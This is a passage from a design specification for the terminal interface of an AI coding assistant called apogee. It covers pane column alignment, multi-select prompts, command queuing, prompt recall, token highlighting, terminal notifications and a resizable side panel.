`no session matches "zzz"`, with the legend down to `^a this/all · ⌫ trim · esc close` — the scope
toggle stays because widening the scope is the other way such a filter can come to match. The pane
opens on the frame after `/sessions`, before the store has answered, on one `loading…` row that
turns the spinner's glyph ahead of the word (`⠶⠶ loading…`) and the legend `esc close` alone:
every other key, a click on the row and a paste are inert, so no other key is advertised, and the
full hint returns with the rows. The glyph is the status line's own — the same `ui.spinner` frame
and colour loop, one column under `classic` and `ui.glyphs: safe` — and it turns while the session
is idle, the one wait the busy indicator leaves to the pane rather than the status line (the status
line's spinner, above); the `/workflows` item view opens on the same row until its item arrives. An empty store closes the pane again with the
note `no saved sessions`, and a list that fails with `could not list sessions: …`. A list that
arrives after `esc` closed the pane, or for an earlier opening of it, changes nothing.

**A firing browses like any other session, and says whose it is.** Each run of a schedule saves a
record of its own, so it appears in the `/sessions` browser among the sessions the human held
themselves — tagged `· ⟳ <schedule>` inside its TITLE cell, after the workspace base the
all-workspaces view puts there. It is a qualifier of the title rather than a tier of its own, for
the reason the workspace base is: it says which standing instruction produced this run, and it is
the fact that survives a rename out of the `<schedule> — <HH:MM>` title a firing is saved under.
Nothing else about the row moves — it orders, resumes, renames and deletes like every other record,
and a record with no schedule identity renders exactly as it did before there were schedules.

**A fork says whose history it branched off.** A record `/fork` cut from another wears its parent's
title as a second qualifier in the same slot, after the schedule tag: `· ⑂ <parent title>`, resolved
from the browser's full list rather than the workspace view, so a parent browsed under another
workspace still names its child. A parent the store no longer holds is named by its id instead —
the fact of the fork outlives the parent. Like `⟳`, `⑂` is one cell wide under either width method
and carries no variation selector, so the tag costs the title column exactly what it looks like it
costs.

**The Column contract.** Every one of those grammars is a row of **cells**, and the pop-up module —
not the code that produced the row — owns the alignment, alongside its marker, highlight, windowing
and truncation. A column is as wide as its widest cell measured in painted display cells (the width
authority again, so CJK and emoji count for what they occupy on screen, not for their runes), and
it is measured over **all** of the pane's rows rather than the eight in the window, so the columns
never shift under the eye while the selection scrolls. Adjacent columns are separated by a
**two-space** gutter and nothing else — no rule between them: the pane already carries a border of
its own, and a second stroke inside it would read as a grid. Each separator glyph leads the
cell it introduces rather than trailing the one before it — `— backend`, `· 32k`, `(:8080)` — so
the `—`, the `·` and the `(` line up down the pane as well as the words after them. Every pop-up
kind has a **fixed schema**: a tier a row does not state is an *empty cell*, which pads like any
other, so an unstated context window or a nameless backend cannot slide the tiers after it
sideways; and a column **no** row in the pane fills collapses away entirely, costing it neither
width nor gutter. The composed line is right-trimmed and then goes through the pane's ordinary
pipeline — the two-cell selection marker in front, the highlight bar across it, truncation to the
inner width with a trailing `…`. That truncation is **whole-row**, never column by column, so a
narrow terminal loses the rightmost tiers rather than scrambling the alignment of the ones still on
screen. A row with a single cell has no columns to align and renders exactly as it did before
columns existed: `@`'s file suggestions, an armed rename buffer in the `/sessions` browser, and a
single-select ask prompt's answers. The **approval prompt's rows are two-cell** — the option and its
`[a]`-style shortcut — so the letters stack into a right-hand column the module derives rather than
the prompt hand-pads, and a pane too narrow for both loses the shortcut cell off the right by the
same whole-row truncation every other grammar takes. The key it drew still answers the prompt. A
**multi-select ask prompt's rows are two-cell the other way round** — a `[✔]`/`[ ]` box first, the
answer after it across the module's own two-space gutter — so the boxes stack into a left-hand
column nothing hand-pads, and an answer too long for the pane **wraps under its own label** rather
than under the box beside it: the continuation lines hang at the label's column, so one option still
reads as one block of prose instead of sliding back under a marker that says nothing about it. A
single-cell row measures a hanging indent of zero and wraps exactly where it always did. And a
block too narrow to hold a hanging marker **plus one text column** measures a hanging indent of zero
as well: the marker and the blank indent under it are **shed whole** and the text wraps flat at the
block's full width. Markers are never *squeezed* — the alternative is a two-column bullet prepended
to a wrap floored at one column, which draws three cells inside a two-cell block and breaks the
absolute width cap, the one rule no surface bends. It is the ladder the pane title above already
spends its width by: the mark that no longer fits is dropped, and the words keep the block. The rule
holds wherever a hang is composed — the transcript's markers and list bullets, a tool block's branch
and gutter, and these rows alike. The
**`/settings` pane's key rows are four-cell** — the key, its value, a source mark naming where the
value came from — `(default)`, `(global)`, `(project)`, `(env)` or `(flag)` — and a last tier
carrying whatever else is true of the row:
the reason the last act on it was refused, else the answer to an act that landed and moved no row —
`· already on macStudio`, or the `· opened in your editor` of an editor started **detached**, which
opened in its own window and left this pane standing where it was — else the boundary note of an
edit that landed at a boundary this session will cross rather than at once
(`· applies at next clear`), else — on a row an environment variable or a flag supplies — that the
source wins again at the next start, or, after a global save under a Project config value, that the
project outranks it, else
the `· ⏎ opens $EDITOR`, `· use /confine` or `· set in the project config` pointer of a key this
pane will not write. That
tier is one column rather than three because a row is only ever one of those things at a time, and
it collapses away on a configuration with nothing read-only and nothing edited yet; the mark before
it is on every row the binary reports a source for, so its column collapses only for rows reported
without one — the same collapse that costs the `/` menu nothing for its
`— runs at idle` tag. **A key this session changed here wears a ` *` on its value cell** — `false *` —
and nothing else: an edit applies on the `⏎` that persists it (ADR 0037), so there is no pending
value to point at and what is left worth saying is which rows were touched. Its **section headings
are single-cell rows**, so they sit at the pane's left
edge rather than inside the key column, and they are rows the module paints and the selection never
lands on; each opens on a **blank spacer row** — except the first, which the description header's own
closing blank already sets off — and is painted a weight **above** the faint rows under it, so the
divisions of a long list are found without being read. The row being **edited** is painted in the
edit tone across its whole width, which is how a row says it is the field. The pane's second step —
the values one enum key may take — is **two-cell**: the value,
and a `(current)` mark on the one the key already holds.

**`␣` ticks a multi-select answer, and `⏎` is still the one send.** A question the model marked
`multi_select` draws that box in front of every answer, and while the box below is empty `␣` ticks
and un-ticks the highlighted row. `↑/↓` still only move the highlight, and no `Send` row is added at
the end of the offering: the key that takes every other decision surface takes this one too. `⏎`
sends **every ticked answer**, one per line, in the order they were offered — and with **nothing**
ticked it sends the highlighted answer alone, so the single-select gesture arrives as the degenerate
case rather than as a second rule to learn. On a single-select question there is nothing to toggle,
so `␣` falls through to the box and types a space, opening the free-text answer it always did.
Typing hides the offering there as it does under any question and `⏎` then sends only what was
typed; deleting back to empty brings the offering back with the ticks exactly as they were, because
a draft the human abandoned should not quietly discard the answers they had already chosen. The hint
under the rows names the extra key and nothing else changes about it:
`↑↓ select · ␣ toggle · ⏎ send · type for a custom answer · esc cancel`, truncated from its right
with the pane's `…` on a width that cannot seat it, like every other hint.

**`/model`'s launcher accept is the one that does not finish on the spot.** Picking a Launch
profile takes the actuation latch and hands the pane's decision to a blocking launcher verb: the
overlay closes, the footer's model slot says `loading <profile>…`, and the launcher's steps arrive
as transcript notes until the beat completes the move. While that latch is held, the paths that
would open an Exchange (a send, `/continue`, `/compact`) and the four switching verbs (`/model`,
`/server`, `/unload-model`, `/stop-server`) are each refused with one line instead of acting; Esc
does not cancel an actuation, because the launcher's own cancel is `/stop-server` once the verb
returns.

**The box never goes dead while the model works.** Every region stays open. A command that needs a
quiescent engine is not hidden — its row fills the menu's `— runs at idle` column in the pane's faint
unselected style, and accepting it anyway **queues** it: the verb token alone is cut out of the
draft and joins the staged band above the box as a `queued command: /verb` row, to run at the next
idle, and the rest of the draft stays exactly as it was.
The tag belongs to the moment rather than to the verb: while the engine is idle no row fills that
cell, so the column collapses and the menu reads exactly as it does when nothing can be gated. The
verbs that only report (`/version`, `/help`, `/skills`, `/usage`, `/inspect`, `/thinking`, `/advice`,
`/mcp`, `/workflows`, `/confine` with no arguments) run there and then, and so do `/schedule` and
`/schedule-stop`, which touch no engine at all: a schedule fires as a run of its own, so creating or
stopping one needs no quiet moment in this session. So do `/sub-agents-server`, which moves only
where the next delegation is spawned, and `/effort`, whose level is read when the next request is
built. **That is the one rule for which panes open mid-run:** a pane opens while the model works
exactly when its verb runs there and then — the five reports (`/usage`, `/inspect`, `/thinking`,
`/advice`, `/mcp`), the `/workflows` view, and the picker as `/effort`, `/schedule`, `/schedule-stop` and
`/sub-agents-server` open it — and every other pane-opening verb (`/model`, `/server`, `/sessions`,
`/settings`, …) wears the tag and opens at the next idle. The one pane no verb opens, a background
workflow's waiting prompt, waits for idle too. `/git` runs there and then as well, but its picker
opens only at idle: typed while the model works it answers at once with the note that git actions
wait for the Turn to end, rather than queueing a pane to open later.

**Prompt recall — ↑ walks what this workspace has already sent.** On an **empty** box ↑ loads the
newest prompt sent from this workspace, caret at its end; further ↑ steps older and stops at the
oldest — the key is still recall's there, so a walk that has hit the bottom moves nothing rather
than jumping the caret; ↓ steps newer, and one ↓ past the newest empties the box again. The box
grows and shrinks around the recalled text like any other value, so a multi-row prompt comes back
at its full height. The walk owns ↑/↓ only while the box holds a freshly recalled entry the human
has taken **no other action in**: any keypress that is not one of those two arrows, and every
non-key edit — a paste, a click in the box, a window resize, the ask borrowing the box — ends
recall mode and the arrows are the caret's again. A typed draft never starts a walk. It is live in
the two states where the box is the human's own, idle and running, and never under an ask, where
↑/↓ move the choice highlight instead. **The session-reset pair `/new`/`/clear` never enters the
walk**: those lines are sent like any other command and recorded like none of them, so ↑ cannot
hand back a line whose ⏎ wipes the session. With `prompt-recall: false` the walk covers only what
was sent since apogee started; nothing is loaded from or written to disk. **A recalled `/command` opens no dropdown**: loading an entry
dismisses the suggestion pane rather than re-deriving it, because that pane claims ↑/↓ before recall
ever sees them — the walk would otherwise be stolen by its own first entry. The pane comes back the
moment the human acts, which is the same moment the arrows do. The empty box advertises the gesture
in its own legend, in both states: `Send a message…  ⏎ send · ⇧⏎/⌥⏎ newline · ↑ recall · ⌃c quit`
at idle, `queue a message…  ⏎ queue · ↑ recall · esc×2 cancel` while the model works — a placeholder is
only ever painted on an empty box, which is exactly the box where ↑ starts a walk. **The idle legend
names ⇧⏎ only on a terminal that negotiated the enhanced keyboard protocol**, which is what makes
that chord arrive as a key of its own rather than as a plain ⏎ — a send. Until the terminal answers
bubbletea's keyboard query (and forever, on one that never will) the legend reads
`Send a message…  ⏎ send · ⌥⏎ newline · ↑ recall · ⌃c quit`, naming only the chord every terminal
delivers; a capable one answers within the first frames and the legend upgrades in place. The
shift+enter binding itself is unconditional either way — the legend is the only thing that adapts.

**Tokens light up when they resolve.** Inside the box a `/token` is painted in the `skill` role
only when it names a skill in the catalog, and an `@path` in the `file-ref` role only when the path
is in the workspace listing. Everything else stays plain prompt text, so the colour is a live
verdict rather than decoration: a typo simply never lights. The two roles are the pair every scheme
must keep tellable apart (ADR 0027), because this is the whole signal. Both accents are drawn on
the box's own interior (`surface`), so the field still reads as one band, and a token wrapped across rows is painted on
every row it spans. A drag-selection drawn over a token wins — selection is painted last.

**What is not here any more.** There is no strip of attached-skill chips above the box, and no
`✦ name` tag row under the sent block either. A skill is its `/token` in the text now, so the
message says what it invokes without a second surface repeating it — and the transcript answers the
same way: the sent user block, and a delivered `⧖` interjection block with it, paints the `/token`
where it stands in the `skill` role, mirroring "Tokens light up when they resolve." above. What the
colour answers to is what differs. In the box it is a live verdict, re-derived against the catalog
on every keystroke. In the transcript it is a **persisted** one: the spans are captured at send
time and stored on the entry, so a replayed session paints exactly what that send resolved to even
if the skill has since been renamed or deleted, and the render path asks the catalog nothing. The
`/` menu's `✦` rows stay as described above — there the glyph tells a skill from a command in a
list of both, which is the one job left to it.

## The terminal hears when apogee waits

A run stopped on the human tells the terminal so, as `ui.notify` says: `bell` writes BEL, `osc9`
writes an OSC 9 desktop notification — `apogee: approval needed` for an approval pane, `apogee:
question` for an ask pane — wrapped in tmux's passthrough while `$TMUX` is set, `both` writes the
two, and `off` writes nothing. It is a write to the terminal, not paint: nothing in the frame
changes with it.

It fires on the transition into awaiting, once. A request that folds after the human answered one
in the same Exchange — a queued child's gate behind the one just ruled on — finds them at the
keyboard and opens silent; the next Exchange's first request notifies again. A background
workflow's prompt notifies on its first offer only: the re-offer after an esc, and the `^a` open
from `/workflows` the human asked for, stay silent. The pickers that share the decision latch never
notify.

A Turn that ends under its own power — `apogee: turn finished`, or `apogee: turn failed` for a
faulted Exchange or a loop error — notifies only while the terminal reports the window blurred: the
frame asks for focus reports, and a terminal that sends none never reads as blurred. A stop and a
`/compact` are the human's own act and stay silent.

## The side panel

On a wide terminal a column on the right of the transcript slot keeps live session state in view
(ADR 0110). It is 44 columns wide by default, and the user resizes it by dragging its separator,
between 24 columns and the window less a 60-column transcript minimum less the scroll-bar column; a
double-click on the separator or `/panel width reset` puts back the 44, and `/panel width <n>` sets
it outright (adr-0110-amend-1108). Its content starts one row below the slot's top edge: the
column's top row is blank, in the docked column, the overlay and Run view alike. The 60 columns
hold for any width the user set, under `auto` and `on` alike; an unset width keeps the show mode's
gate floor (100 columns in `auto`, 80 in `on`), and the column still docks only from a 137-column
window, 117 in `on` (adr-0110-amend-1110). Its shape, sections, thresholds, pointer rules and
keyboard are specced in [`docs/layout/side-panel-layout.md`](docs/layout/side-panel-layout.md).
The keyboard reaches it through **navigation mode** (ADR 0111): the block cursor's walk spans two
regions, the transcript and the panel, `→` and `←` move between them, and `↑`/`↓`, `⏎`, `esc` and
`^x` mean the same in both — the panel's stops are its click targets, and `⏎` on one is that click.
The cursor's row wears a `▌` as well as the selection tone, over the transcript row's marker cell or
in the panel's gutter cell right of the separator, and only the region the cursor stands in is
painted. On a window under the panel's threshold (`show` not `off`), `→` or bare `/panel` opens the
column as an **overlay** over the transcript slot's right edge, at its width clamped to the window
(ADR 0111 D7): it lives exactly while the cursor stands in the panel — `←`, `esc`, a `⏎` that opens a
detail or a click outside it (which passes through) closes it — clicks inside act as on the docked
column, it has no grip, and it paints over the transcript's rows without re-wrapping them, so the
slot and every wrapped line stay the window's. The
rule that binds the rest of the frame is stated here: **the panel's column appears or vanishes only
when the window crosses a threshold or the user changes `ui.side-panel.show`, and changes width
only on a deliberate act of the user's — a separator drag, a double-click, `/panel width` or a
`/settings` edit — or, within that clamp, on a terminal resize**. Nothing a section shows or hides
moves it, so live content never re-wraps the transcript, the same promise the scroll bar keeps. A
separator drag re-wraps the transcript live, once per burst of queued motions at the latest
width, on a settle of its own: no mouse motion repaints the frame. While it shows, the transcript slot and every
pane painted in it are the slot's width, and the top rule, status line, prompt box and footer keep
the window's.
